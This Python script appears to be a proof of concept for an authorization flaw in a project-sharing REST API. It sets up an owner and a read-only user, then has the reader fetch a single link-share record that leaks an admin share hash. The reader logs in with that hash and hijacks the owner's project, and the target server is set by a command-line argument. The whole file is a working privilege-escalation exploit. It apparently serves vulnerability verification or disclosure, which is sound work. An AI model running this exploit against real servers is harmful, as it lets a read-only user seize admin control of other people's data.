import sys, json, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, token=None, body=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw

def fail(msg):
    print("FAIL:", msg)
    sys.exit(1)

try:
    sfx = "".join(random.choice(string.ascii_lowercase) for _ in range(8))
    pw = "Passw0rd!" + sfx
    tokens = {}
    for role in ("owner", "reader"):
        u = f"{role}{sfx}"
        st, b = req("POST", "/register", body={"username": u, "email": u + "@example.com", "password": pw})
        if st != 200:
            fail(f"register {u}: {st} {b}")
        st, b = req("POST", "/login", body={"username": u, "password": pw})
        if st != 200:
            fail(f"login {u}: {st} {b}")
        tokens[role] = (u, b["token"])
    owner_tok = tokens["owner"][1]
    reader_name, reader_tok = tokens["reader"]

    # Owner creates a project and shares it READ-ONLY with reader
    st, proj = req("PUT", "/projects", owner_tok, {"title": "private project"})
    if st not in (200, 201):
        fail(f"create project: {st} {proj}")
    pid = proj["id"]
    st, b = req("PUT", f"/projects/{pid}/users", owner_tok, {"username": reader_name, "permission": 0})
    if st not in (200, 201):
        fail(f"share project with reader: {st} {b}")

    # Owner creates an ADMIN link share
    st, share = req("PUT", f"/projects/{pid}/shares", owner_tok, {"permission": 2, "name": "admin link"})
    if st not in (200, 201):
        fail(f"create admin link share: {st} {share}")
    sid, real_hash = share["id"], share["hash"]
    print(f"[setup] project {pid}, admin link share id={sid}")

    # Control 1: the read-only user may NOT list link shares (needs project admin)
    st, b = req("GET", f"/projects/{pid}/shares", reader_tok)
    print(f"[control] reader GET /projects/{pid}/shares -> {st}")
    if st != 403:
        fail("control failed: read-only user can list link shares")
    # Control 2: the read-only user may NOT modify the project
    st, b = req("POST", f"/projects/{pid}", reader_tok, {"title": "changed by reader"})
    print(f"[control] reader POST /projects/{pid} (update) -> {st}")
    if st != 403:
        fail("control failed: read-only user can update project")

    # Gap: the single-share read endpoint only checks project READ access
    st, b = req("GET", f"/projects/{pid}/shares/{sid}", reader_tok)
    print(f"[gap] reader GET /projects/{pid}/shares/{sid} -> {st}")
    if st != 200 or not isinstance(b, dict) or b.get("hash") != real_hash:
        fail(f"single-share read did not leak hash: {st} {b}")
    print(f"[gap] leaked admin link share hash: {b['hash']} (permission={b.get('permission')})")

    # Escalation: log in with the leaked admin link share hash
    st, b = req("POST", f"/shares/{b['hash']}/auth")
    if st != 200 or "token" not in b:
        fail(f"link share auth failed: {st} {b}")
    admin_tok = b["token"]
    new_title = "hijacked " + sfx
    st, b = req("POST", f"/projects/{pid}", admin_tok, {"title": new_title})
    print(f"[gap] update project using leaked admin share token -> {st}")
    if st != 200:
        fail(f"admin action via leaked share failed: {st} {b}")
    st, b = req("GET", f"/projects/{pid}", owner_tok)
    if st != 200 or b.get("title") != new_title:
        fail(f"project title not changed: {st} {b}")
    print(f"[gap] owner now sees project title: {b['title']!r}")
    print("PROOF: OK")
    sys.exit(0)
except SystemExit:
    raise
except Exception as e:
    fail(f"exception: {e!r}")
